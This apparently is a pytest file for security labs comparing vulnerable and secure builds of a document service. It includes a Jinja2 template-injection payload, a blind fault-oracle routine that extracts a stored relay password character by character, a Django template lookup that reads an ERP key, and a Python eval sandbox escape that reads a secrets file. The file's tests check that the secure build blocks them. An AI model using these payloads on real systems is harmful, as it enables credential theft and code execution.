"""SOAP API labs on the Python image: SOAP-01 letter closings, SOAP-04 template validation faults, SOAP-05 report
headers and SOAP-06 discount formulas. Legitimate input behaves the same in both builds, the exploit works on the
vulnerable implementation and fails on the secure one."""
from __future__ import annotations

import string

from conftest import TOKEN, run
from payloads import localise

ALPHABET = string.ascii_lowercase + string.digits
ORG = {"name": "Kestrel Ridge Distribution", "legal_name": "Kestrel Ridge Distribution Ltd",
       "address": "Unit 7, Harrowgate Business Park, Leeds LS12 6DP", "support_email": "support@kestrelridge.example",
       "vat_number": "GB 284 6631 09"}

# ---------------------------------------------------------------- SOAP-01 letter closing (Jinja2)
LETTER = {"date": "03 Dec 2026", "reference": "KRD-10053/LTR", "subject": "Your account review"}
CUSTOMER = {"name": "Alder & Finch Engineering", "contact_name": "Hannah Reid", "address_line1": "63 Albion Street",
            "city": "Edinburgh", "postcode": "EH24 1DB", "country": "GB"}
SENDER = {"full_name": "Aisha Khan", "title": "Customer Support Lead", "company": "Kestrel Ridge Distribution",
          "email": "aisha.khan@kestrelridge.example"}
BODY = "Thank you for your order history this year.\n\nYour account manager will call you next week."
CLOSING_LEGIT = "Yours sincerely,"
CLOSING_EXPLOIT = "{{4817*2903}}"


def letter(make_worker, mode, closing, body=BODY):
    return run(make_worker("api_soap_letter", mode), "api.soap.letter",
               {"letter": LETTER, "customer": CUSTOMER, "sender": SENDER, "org": ORG, "body": body,
                "closing": closing})


def test_soap01_legitimate_letter_is_identical_in_both_builds(make_worker):
    for closing in (CLOSING_LEGIT, ""):
        vulnerable, secure = letter(make_worker, "vulnerable", closing), letter(make_worker, "secure", closing)
        assert vulnerable[0] == secure[0] == 200 and vulnerable[1]["result"] == secure[1]["result"]
    html = letter(make_worker, "secure", CLOSING_LEGIT)[1]["result"]["html"]
    assert "Dear Hannah Reid," in html and "Alder &amp; Finch Engineering" in html and CLOSING_LEGIT in html
    assert "<p>Your account manager will call you next week.</p>" in html and "Aisha Khan" in html
    assert "Kind regards," in letter(make_worker, "secure", "")[1]["result"]["html"]


def test_soap01_closing_is_template_source_when_vulnerable(make_worker):
    status, body = letter(make_worker, "vulnerable", CLOSING_EXPLOIT)
    assert status == 200 and "13983751" in body["result"]["html"] and CLOSING_EXPLOIT not in body["result"]["html"]
    status, body = letter(make_worker, "vulnerable", "Kind regards, {{ sender.full_name }}")
    assert "Kind regards, Aisha Khan" in body["result"]["html"]
    status, body = letter(make_worker, "vulnerable", "{{ 7*'7' }}")
    assert "7777777" in body["result"]["html"]
    status, body = letter(make_worker, "vulnerable", "{{ 7*7 }")
    assert status == 422 and body["error"].startswith("Template error:")


def test_soap01_body_is_never_template_source(make_worker):
    for mode in ("vulnerable", "secure"):
        status, body = letter(make_worker, mode, CLOSING_LEGIT, body=CLOSING_EXPLOIT)
        assert status == 200 and "13983751" not in body["result"]["html"] and CLOSING_EXPLOIT in body["result"]["html"]


def test_soap01_secure_prints_the_closing_as_text(make_worker):
    status, body = letter(make_worker, "secure", CLOSING_EXPLOIT)
    assert status == 200 and CLOSING_EXPLOIT in body["result"]["html"] and "13983751" not in body["result"]["html"]
    status, body = letter(make_worker, "secure", "<b>{{ 7*7 }}</b>")
    assert "&lt;b&gt;{{ 7*7 }}&lt;/b&gt;" in body["result"]["html"]
    status, body = letter(make_worker, "secure", "{{ 7*7 }")
    assert status == 200 and "{{ 7*7 }" in body["result"]["html"]


def test_soap01_input_limits(make_worker):
    for mode in ("vulnerable", "secure"):
        assert letter(make_worker, mode, "x" * 1001)[0] == 422
        status, body = letter(make_worker, mode, CLOSING_LEGIT, body=" ")
        assert status == 422 and body["error"] == "Enter a letter body."


# ---------------------------------------------------------------- SOAP-04 template validation (Jinja2, blind)
PASSWORD = "k7m2x9qa"
SAMPLE = {"request": {"number": "PR-2026-0042", "amount": "32,000.00", "currency": "GBP", "department": "Finance",
                      "vendor": "Northgate Audit LLP", "requester": "Grace Ito"},
          "approver": {"full_name": "Priya Raman", "email": "priya.raman@kestrelridge.example"},
          "workflow": {"name": "Purchase request approval", "step": "Finance review"}}
BODY_LEGIT = "Hello {{ approver.full_name }}, {{ request.number }} ({{ request.amount }}) needs your approval."


def validate(w, body, subject="Approval needed: {{ request.number }}"):
    status, result = run(w, "api.soap.validate", {"subject": subject, "body": body, "sample": SAMPLE})
    return status, result


def validate_worker(make_worker, mode):
    return make_worker("api_soap_validate", mode, {"relay_password": PASSWORD})


def probe(index: int, chars: str) -> str:
    """Invalid (a fault) when password[index] is one of `chars`."""
    return "{%% if tenant.mail_relay.password[%d] in '%s' %%}{{ 1/0 }}{%% endif %%}" % (index, chars)


def faults(w, body) -> bool:
    return validate(w, body)[0] == 422


def extract(w) -> str:
    out = ""
    for index in range(8):
        position = sum(1 << bit for bit in range(6)
                       if faults(w, probe(index, "".join(c for i, c in enumerate(ALPHABET) if i >> bit & 1))))
        out += ALPHABET[position] if position < len(ALPHABET) else "?"
    return out


def test_soap04_legitimate_template_is_valid_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        w = validate_worker(make_worker, mode)
        status, result = validate(w, BODY_LEGIT)
        assert status == 200 and result["result"] == {"valid": True}
        status, result = validate(w, "{% if %}")
        assert status == 422 and result["error"] == "The template is not valid."
        assert validate(w, "{{ 1/0 }}")[0] == 422 and validate(w, "{% if false %}{{ 1/0 }}{% endif %}")[0] == 200


def test_soap04_fault_oracle_extracts_the_relay_password_when_vulnerable(make_worker):
    w = validate_worker(make_worker, "vulnerable")
    assert faults(w, "{% if tenant.mail_relay.password[0] == 'k' %}{{ 1/0 }}{% endif %}")
    assert not faults(w, "{% if tenant.mail_relay.password[0] == 'a' %}{{ 1/0 }}{% endif %}")
    assert extract(w) == PASSWORD


def test_soap04_secure_context_has_no_relay_password(make_worker):
    w = validate_worker(make_worker, "secure")
    answers = {faults(w, probe(0, c)) for c in ALPHABET}
    assert len(answers) == 1
    assert extract(w) != PASSWORD
    assert faults(w, "{{ ''.__class__.__mro__ }}")


# ---------------------------------------------------------------- SOAP-05 report header (Django)
ERP_KEY = "erp-5e4d3c2b1a0f9e8d7c6b5a49"
REPORT = {"id": "2", "name": "Monthly revenue", "title": "Monthly revenue", "description": "Invoiced revenue",
          "dataset": "invoices", "period": "November 2026", "row_count": "96", "generated_at": "03 Dec 2026 09:00",
          "owner": "Leo Martins"}
STORED_HEADER = ("<h1>{{ report.title }}</h1>\n<p class=\"meta\">{{ org.name }} · {{ report.period }} · "
                 "{{ report.row_count }} rows</p>")
HEADER_EXPLOIT = "{{ org.settings.connectors.erp.credentials.api_key }}"


def report_header(make_worker, mode, template):
    w = make_worker("api_soap_report", mode, {"erp_api_key": ERP_KEY})
    return run(w, "api.soap.report", {"header": template, "report": REPORT})


def test_soap05_stored_and_custom_headers_are_identical_in_both_builds(make_worker):
    for template in (STORED_HEADER, "<h2>{{ report.name }}</h2><p>{{ org.legal_name }} · {{ org.settings.currency }}</p>"):
        vulnerable, secure = report_header(make_worker, "vulnerable", template), report_header(make_worker, "secure", template)
        assert vulnerable[0] == secure[0] == 200 and vulnerable[1]["result"] == secure[1]["result"]
    html = report_header(make_worker, "secure", STORED_HEADER)[1]["result"]["header_html"]
    assert "<h1>Monthly revenue</h1>" in html and "Kestrel Ridge Distribution Ltd · November 2026 · 96 rows" in html


def test_soap05_organisation_object_discloses_the_erp_key_when_vulnerable(make_worker):
    status, body = report_header(make_worker, "vulnerable", "{{ org.settings.connectors }}")
    assert status == 200 and "Connector: SAP S/4HANA Cloud (connected)" in body["result"]["header_html"]
    status, body = report_header(make_worker, "vulnerable", HEADER_EXPLOIT)
    assert status == 200 and body["result"]["header_html"] == ERP_KEY
    status, body = report_header(make_worker, "vulnerable", "{% if %}")
    assert status == 422 and body["error"].startswith("Template error:")


def test_soap05_secure_view_model_holds_no_secret(make_worker):
    for template in (HEADER_EXPLOIT, "{{ org.settings }}", "{{ org }}", "{{ org.settings.connectors }}"):
        status, body = report_header(make_worker, "secure", template)
        assert ERP_KEY not in str(body) and "Connector" not in str(body), template
    assert report_header(make_worker, "secure", "{% if %}")[1]["error"] == "The template could not be rendered."


# ---------------------------------------------------------------- SOAP-06 discount formula (Python eval)
QUOTE = {"subtotal": 18450.0, "quantity": 60, "customer": {"segment": "Gold", "region": "Scotland", "years": 5}}
FORMULA_LEGIT = "subtotal * 0.05 if customer.segment == 'Gold' else 0"
FORMULA_EXPLOIT = localise(
    "[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
    "._module.__builtins__['open']('/srv/worker/secrets/node-token').read()")


def quote(make_worker, mode, formula):
    return run(make_worker("api_soap_rating", mode), "api.soap.rating", {"formula": formula, "quote": QUOTE})


def test_soap06_legitimate_formulas_are_identical_in_both_builds(make_worker):
    for formula, expected in ((FORMULA_LEGIT, 922.5), ("min(subtotal * 0.1, 500)", 500),
                              ("quantity >= 50 and customer.years > 3", True),
                              ("round(subtotal * 0.03, 2) if customer.region in ['Scotland', 'North'] else 0", 553.5)):
        vulnerable, secure = quote(make_worker, "vulnerable", formula), quote(make_worker, "secure", formula)
        assert vulnerable[0] == secure[0] == 200 and vulnerable[1]["result"] == secure[1]["result"], formula
        assert secure[1]["result"]["value"] == expected, formula


def test_soap06_empty_builtins_do_not_stop_the_formula_when_vulnerable(make_worker):
    status, body = quote(make_worker, "vulnerable", FORMULA_EXPLOIT)
    assert status == 200 and TOKEN in body["result"]["value"] and body["result"]["numeric"] is False
    status, body = quote(make_worker, "vulnerable", "open('/etc/hostname')")
    assert status == 422 and "NameError" in body["error"]


def test_soap06_secure_interpreter_refuses_everything_else(make_worker):
    for formula in (FORMULA_EXPLOIT, "().__class__", "__import__('os')", "customer.__dict__", "[1][0]",
                    "'a' * 1000000"):
        status, body = quote(make_worker, "secure", formula)
        assert status == 422 and TOKEN not in str(body), formula
        assert body["error"] == "The formula is not valid: unsupported expression.", formula
    assert quote(make_worker, "secure", "subtotal / 0")[1]["error"] == "The formula could not be evaluated for this quote."
